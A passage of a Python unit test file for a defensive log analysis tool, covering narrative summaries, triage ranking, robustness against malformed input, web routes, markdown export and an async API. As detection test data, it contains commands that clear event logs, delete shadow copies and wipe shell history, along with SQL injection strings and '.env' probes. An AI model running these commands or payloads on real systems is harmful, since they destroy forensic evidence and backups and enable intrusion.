                    "stamped.log",
                )
            },
            content_type="multipart/form-data",
        )
        self.assertEqual(response.status_code, 200)
        self.assertNotIn(b"> records with usable timestamps", response.data)
        self.assertIn(b"2 records with usable timestamps", response.data)
        self.assertIn(b"2 timestamped records", response.data)


class NarrativeTests(unittest.TestCase):
    def test_narrative_is_present_and_in_serialization(self):
        report = analyze_text("2026-10-09T10:00:00Z ERROR disk unavailable")
        narrative = report.narrative
        self.assertTrue(narrative["headline"])
        self.assertTrue(narrative["sentences"])
        self.assertEqual(
            report.to_dict()["narrative"]["headline"], narrative["headline"]
        )

    def test_no_detection_wording_does_not_claim_the_log_is_clean(self):
        report = analyze_text("2026-10-09T10:00:00Z INFO service started")
        narrative = report.narrative
        self.assertTrue(narrative["nothing_detected"])
        detections = next(
            item for item in narrative["sentences"] if item["label"] == "Detections"
        )
        self.assertIn("not that the activity was benign", detections["text"])

    def test_time_sentence_explains_why_time_panels_are_empty(self):
        report = analyze_text("Dec 24 06:55:46 host sshd[42]: Failed password for root")
        window = next(
            item for item in report.narrative["sentences"] if item["label"] == "Time"
        )
        self.assertIn("no timeline could be built", window["text"])
        self.assertIn("omit the year", window["text"])

    def test_triage_shows_one_entry_per_rule(self):
        text = "\n".join(
            f"Dec 24 06:55:{index:02d} host sshd[42]: Failed password for root from "
            f"198.51.100.{index} port 22 ssh2"
            for index in range(6)
        )
        report = analyze_text(text)
        rules = [item["rule_id"] for item in report.narrative["triage"]]
        self.assertEqual(len(rules), len(set(rules)), "triage repeated a rule")

    def test_triage_prefers_the_largest_instance_of_a_rule(self):
        lines = []
        for index in range(1):
            lines.extend(
                f"Dec 24 07:0{index}:{n:02d} host sshd[42]: Failed password for root "
                f"from 10.0.0.1 port 22 ssh2"
                for n in range(10)
            )
        for index in range(2):
            lines.extend(
                f"Dec 24 08:0{index}:{n:02d} host sshd[42]: Failed password for root "
                f"from 10.0.0.2 port 22 ssh2"
                for n in range(10)
            )
        report = analyze_text("\n".join(lines))
        entry = next(
            item
            for item in report.narrative["triage"]
            if item["rule_id"] == "repeated-authentication-failures"
        )
        self.assertEqual(entry["ip"], "10.0.0.2")
        self.assertEqual(entry["count"], 20)

    def test_triage_is_capped_and_ranked_by_severity(self):
        report = analyze_text(
            "\n".join([
                "wevtutil cl Security",
                "vssadmin delete shadows /all /quiet",
                '203.0.113.9 - - [10/Oct/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 1',
                "history -c",
            ])
        )
        triage = report.narrative["triage"]
        self.assertLessEqual(len(triage), 3)
        self.assertEqual([item["rank"] for item in triage], list(range(1, len(triage) + 1)))
        severities = [SEVERITY_ORDER[item["severity"]] for item in triage]
        self.assertEqual(severities, sorted(severities, reverse=True))

    def test_caveats_flag_generic_parsing_and_always_hedge(self):
        report = analyze_text("an unstructured vendor message that matches nothing")
        caveats = report.narrative["caveats"]
        self.assertTrue(any("generic fallback" in note for note in caveats))
        self.assertTrue(
            any("not proof that the system is uncompromised" in note for note in caveats)
        )

    def test_caveats_flag_capped_evidence(self):
        report = analyze_lines("Failed password for root from 192.0.2.9\n" for _ in range(5_005))
        caveats = report.narrative["caveats"]
        self.assertTrue(any("capped to bound memory" in note for note in caveats))

    def test_narrative_handles_empty_input(self):
        report = analyze_lines([])
        self.assertIn("No non-empty records", report.narrative["headline"])
        self.assertTrue(
            any("not a clean bill of health" in note for note in report.narrative["caveats"])
        )


class ReliabilityTests(unittest.TestCase):
    """Untrusted input must never abort a scan."""

    def test_oversized_line_is_reported_and_not_scanned_in_full(self):
        payload = "INFO " + "x" * 50_000 + " UNION SELECT password FROM users"
        report = analyze_text(payload)
        self.assertEqual(report.total_lines, 1)
        self.assertEqual(report.scan_truncated_lines, 1)
        self.assertEqual(report.suspicious_event_count, 0)

    def test_injection_within_the_scan_window_is_still_detected(self):
        report = analyze_text("id=1 UNION SELECT password FROM users")
        self.assertEqual(report.suspicious_event_count, 1)

    def test_nul_bytes_are_counted(self):
        report = analyze_lines(["INFO ok\x00binary junk\n", "INFO second\n"])
        self.assertEqual(report.nul_lines, 1)

    def test_bytes_lines_are_tolerated(self):
        report = analyze_lines([b"2026-10-09T10:00:00Z INFO bytes input\n"])
        self.assertEqual(report.total_lines, 1)
        self.assertEqual(report.parsed_entries, 1)

    def test_hostile_shapes_do_not_raise(self):
        hostile = [
            "",
            "\n",
            "\r\n",
            "\x00" * 100,
            " " * 10_000,
            "\t" * 500,
            "{" * 500,
            "[" * 200 + "]" * 200,
            "\ufffd" * 50,
            "a" * 200_000,
            "\x1b[31mANSI coloured INFO\x1b[0m",
            "GET " + "/x" * 20_000 + " HTTP/1.1 200",
            "-" * 1_000,
            "=" * 1_000,
            "\U0001f600 emoji log INFO",
            "203.0.113.1 - - [bad timestamp] \"GET / HTTP/1.1\" 999 0",
        ]
        report = analyze_lines(hostile)
        self.assertEqual(report.total_lines, len(hostile))

    def test_json_with_a_huge_integer_does_not_abort_the_scan(self):
        # json.loads raises ValueError (not JSONDecodeError) past the integer
        # string-conversion limit, which used to kill the whole analysis.
        huge = '{"message":"ok","level":"INFO","n":' + "1" * 5_000 + "}"
        report = analyze_lines([huge, "2026-10-09T10:00:00Z INFO after\n"])
        self.assertEqual(report.total_lines, 2)
        self.assertEqual(report.parsed_entries, 2)

    def test_deeply_nested_json_does_not_abort_the_scan(self):
        nested = '{"message":"ok","deep":' + "[" * 400 + "]" * 400 + "}"
        report = analyze_lines([nested, "INFO plain\n"])
        self.assertEqual(report.total_lines, 2)

    def test_crlf_and_missing_trailing_newline_are_handled(self):
        report = analyze_lines(
            ["2026-10-09T10:00:00Z INFO one\r\n", "2026-10-09T10:00:01Z INFO two"]
        )
        self.assertEqual(report.parsed_entries, 2)
        self.assertEqual(report.levels.get("INFO"), 2)


class LogTypeIconTests(unittest.TestCase):
    """Each platform gets its own recognisable mark."""

    def setUp(self):
        self.client = create_app({"TESTING": True}).test_client()

    def upload(self, text, name="icons.log"):
        return self.client.post(
            "/analyze",
            data={"log_file": (io.BytesIO(text.encode()), name)},
            content_type="multipart/form-data",
        )

    def test_platform_icons_render_distinct_geometry(self):
        from jinja2 import Environment, FileSystemLoader

        templates = Path(__file__).resolve().parents[1] / "src/log_analyzer/templates"
        env = Environment(loader=FileSystemLoader(str(templates)), autoescape=True)
        module = env.get_template("_icons.html").make_module()

        rendered = {
            source: str(module.source_icon(source, 20))
            for source in ("android", "windows", "mac", "linux", "apache")
        }
        for source, markup in rendered.items():
            with self.subTest(source=source):
                self.assertIn("<svg", markup)
                self.assertNotIn("&lt;", markup, "icon markup was HTML-escaped")
                self.assertIn("</svg>", markup)
        self.assertEqual(
            len(set(rendered.values())), len(rendered), "platform icons are not distinct"
        )

    def test_android_log_reports_the_android_format(self):
        response = self.upload(
            "03-17 16:13:38.811  1702  2395 D WindowManager: printFreezingDisplayLogs\n"
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"<svg", response.data)
        self.assertIn(b"ANDROID FORMAT", response.data)

    def test_windows_log_reports_the_windows_format(self):
        response = self.upload("2016-09-28 04:30:30, Info                  CBS    Loaded\n")
        self.assertIn(b"WINDOWS FORMAT", response.data)

    def test_unknown_source_still_renders_an_icon(self):
        response = self.upload("totally unstructured vendor message\n")
        self.assertEqual(response.status_code, 200)
        self.assertIn(b"<svg", response.data)


class WorkspaceEnhancementsTests(unittest.TestCase):
    def setUp(self):
        from log_analyzer.web import _reports

        _reports.clear()
        self.client = create_app({"TESTING": True}).test_client()

    def test_markdown_export_includes_summary_findings_integrity_and_caveats(self):
        from log_analyzer import render_markdown_report

        report = analyze_text(
            '203.0.113.9 - - [09/Oct/2026:10:12:13 +0000] "GET /.env HTTP/1.1" 404 4\n'
            '203.0.113.9 - - [09/Oct/2026:10:12:14 +0000] "GET /login?x=1%27%20OR%201=1 HTTP/1.1" 200 12\n'
        )
        md = render_markdown_report(report, title="sample-web.log")
        self.assertIn("# Log Analysis Brief: sample-web.log", md)
        self.assertIn("## Summary Metrics", md)
        self.assertIn("## What This Log Shows", md)
        self.assertIn("## Findings", md)
        self.assertIn("## Top IP Activity", md)
        self.assertIn("## Limits & Caveats", md)
        self.assertIn("203.0.113.9", md)

    def test_cli_markdown_and_output_file(self):
        from log_analyzer.cli import main as cli_main

        with tempfile.TemporaryDirectory() as tmpdir:
            log_path = Path(tmpdir) / "sample.log"
            out_path = Path(tmpdir) / "brief.md"
            log_path.write_text(
                '198.51.100.7 - - [09/Oct/2026:10:12:13 +0000] "GET /.env HTTP/1.1" 404 4\n',
                encoding="utf-8",
            )
            with mock.patch("sys.argv", ["log-analyser", str(log_path), "--markdown", "--output", str(out_path)]):
                exit_code = cli_main()
            self.assertEqual(exit_code, 0)
            written = out_path.read_text(encoding="utf-8")
            self.assertIn("# Log Analysis Brief:", written)
            self.assertIn("198.51.100.7", written)

    def test_web_history_compare_delete_and_clear(self):
        from log_analyzer.web import _reports

        resp1 = self.client.post(
            "/analyze",
            data={
                "redirect": "true",
                "log_file": (
                    io.BytesIO(b"2026-10-09T10:00:00Z INFO baseline healthy\n"),
                    "baseline.log",
                ),
            },
            content_type="multipart/form-data",
        )
        self.assertEqual(resp1.status_code, 302)
        resp2 = self.client.post(
            "/analyze",
            data={
                "redirect": "true",
                "log_file": (
                    io.BytesIO(
                        b'203.0.113.50 - - [09/Oct/2026:10:12:13 +0000] "GET /.env HTTP/1.1" 404 4\n'
                    ),
                    "incident.log",
                ),
            },
            content_type="multipart/form-data",
        )
        self.assertEqual(resp2.status_code, 302)
        ids = list(_reports.keys())
        self.assertEqual(len(ids), 2)

        history_page = self.client.get("/history")
        self.assertEqual(history_page.status_code, 200)
        self.assertIn(b"baseline.log", history_page.data)
        self.assertIn(b"incident.log", history_page.data)

        compare_page = self.client.get(f"/compare?left={ids[0]}&right={ids[1]}")
        self.assertEqual(compare_page.status_code, 200)
        self.assertIn(b"Summary comparison", compare_page.data)
        self.assertIn(b"203.0.113.50", compare_page.data)

        delete_resp = self.client.post(f"/report/{ids[0]}/delete", follow_redirects=True)
        self.assertEqual(delete_resp.status_code, 200)
        self.assertEqual(len(_reports), 1)

        clear_resp = self.client.post("/history/clear", follow_redirects=True)
        self.assertEqual(clear_resp.status_code, 200)
        self.assertEqual(len(_reports), 0)

    def test_web_markdown_export_route_downloads_brief(self):
        from log_analyzer.web import _reports

        self.client.post(
            "/analyze",
            data={
                "redirect": "true",
                "log_file": (
                    io.BytesIO(b"Failed password for root from 192.0.2.55\n"),
                    "auth.log",
                ),
            },
            content_type="multipart/form-data",
        )
        report_id = list(_reports.keys())[-1]
        export_resp = self.client.get(f"/report/{report_id}/export.md")
        self.assertEqual(export_resp.status_code, 200)
        self.assertIn("text/markdown", export_resp.content_type)
        self.assertIn(b"# Log Analysis Brief: auth.log", export_resp.data)

    def test_event_rows_preserve_extra_fields(self):
        report = analyze_text(
            "2026-10-09 10:00:00,123 INFO [main] org.apache.hadoop.Test: starting\n"
        )
        self.assertTrue(report.event_rows)
        self.assertIn("extra", report.event_rows[0])
        self.assertEqual(report.event_rows[0]["extra"].get("thread"), "main")

    def test_home_and_upload_pages_render_drag_drop_paste_and_theme_toggle(self):
        for route in ("/", "/upload"):
            page = self.client.get(route)
            self.assertEqual(page.status_code, 200)
            self.assertIn(b"drop-zone", page.data)
            self.assertIn(b"paste-log-text", page.data)
            self.assertIn(b"theme-toggle", page.data)

    def test_multi_page_static_website_links_and_assets_exist(self):
        docs_dir = Path(__file__).resolve().parents[1] / "docs"
        pages = [
            "index.html",
            "features.html",
            "formats.html",
            "cli.html",
            "benchmarks.html",
            "screenshots.html",
        ]
        self.assertTrue((docs_dir / ".nojekyll").is_file())
        for name in pages:
            page_path = docs_dir / name
            self.assertTrue(page_path.is_file(), f"missing static page: {name}")
            html = page_path.read_text(encoding="utf-8")
            for attr in re.findall(r'(?:href|src)="([^"]+)"', html):
                if attr.startswith(("http://", "https://", "#")):
                    continue
                target = attr.split("#", 1)[0]
                if not target:
                    continue
                self.assertTrue(
                    (docs_dir / target).exists(),
                    f"broken local link {attr!r} in {name}",
                )

    def test_hashing_text_stream_decompresses_gzip_while_digesting_raw_bytes(self):
        import gzip
        from log_analyzer.forensics import HashingTextStream

        raw_log = b"2026-10-09T10:00:00Z INFO compressed service started\n"
        gz_payload = gzip.compress(raw_log)
        stream = HashingTextStream(io.BytesIO(gz_payload))
        lines = list(stream)
        digest = stream.digest
        byte_count = stream.bytes_read
        stream.close()

        self.assertTrue(stream.is_compressed)
        self.assertEqual(lines, ["2026-10-09T10:00:00Z INFO compressed service started\n"])
        self.assertEqual(byte_count, len(gz_payload))
        self.assertEqual(digest, hashlib.sha256(gz_payload).hexdigest())

    def test_api_health_reports_and_async_analysis_endpoints(self):
        import time

        health = self.client.get("/api/health")
        self.assertEqual(health.status_code, 200)
        health_data = health.get_json()
        self.assertEqual(health_data["status"], "ok")
        self.assertGreaterEqual(health_data["max_upload_bytes"], 1024 * 1024 * 1024)

        resp = self.client.post(
            "/api/analyze-async",
            data={
                "log_file": (
                    io.BytesIO(b'203.0.113.5 - - [09/Oct/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 10\n'),
                    "async.log",
                )
            },
            content_type="multipart/form-data",
        )
        self.assertEqual(resp.status_code, 202)
        payload = resp.get_json()
        poll_url = payload["poll_url"]

        snapshot = None
        for _ in range(50):
            poll = self.client.get(poll_url)
            self.assertEqual(poll.status_code, 200)
            snapshot = poll.get_json()
            if snapshot["status"] == "done":
                break
            time.sleep(0.05)

        self.assertIsNotNone(snapshot)
        self.assertEqual(snapshot["status"], "done")
        self.assertTrue(snapshot["report_id"])

        detail = self.client.get(f"/api/report/{snapshot['report_id']}")
        self.assertEqual(detail.status_code, 200)
        self.assertEqual(detail.get_json()["filename"], "async.log")

        listing = self.client.get("/api/reports")
        self.assertEqual(listing.status_code, 200)
        self.assertEqual(len(listing.get_json()["reports"]), 1)

    def test_benchmark_module_runs_and_reports_metrics(self):
        from log_analyzer.benchmark import run_benchmark

        data = run_benchmark(sizes=(50,))
        self.assertEqual(len(data["runs"]), 1)
        self.assertEqual(data["runs"][0]["lines"], 50)
        self.assertGreater(data["runs"][0]["records_per_second"], 0)


def cross_tabs(statistics):
    return statistics.get("crosstabs", [])


if __name__ == "__main__":
    unittest.main()


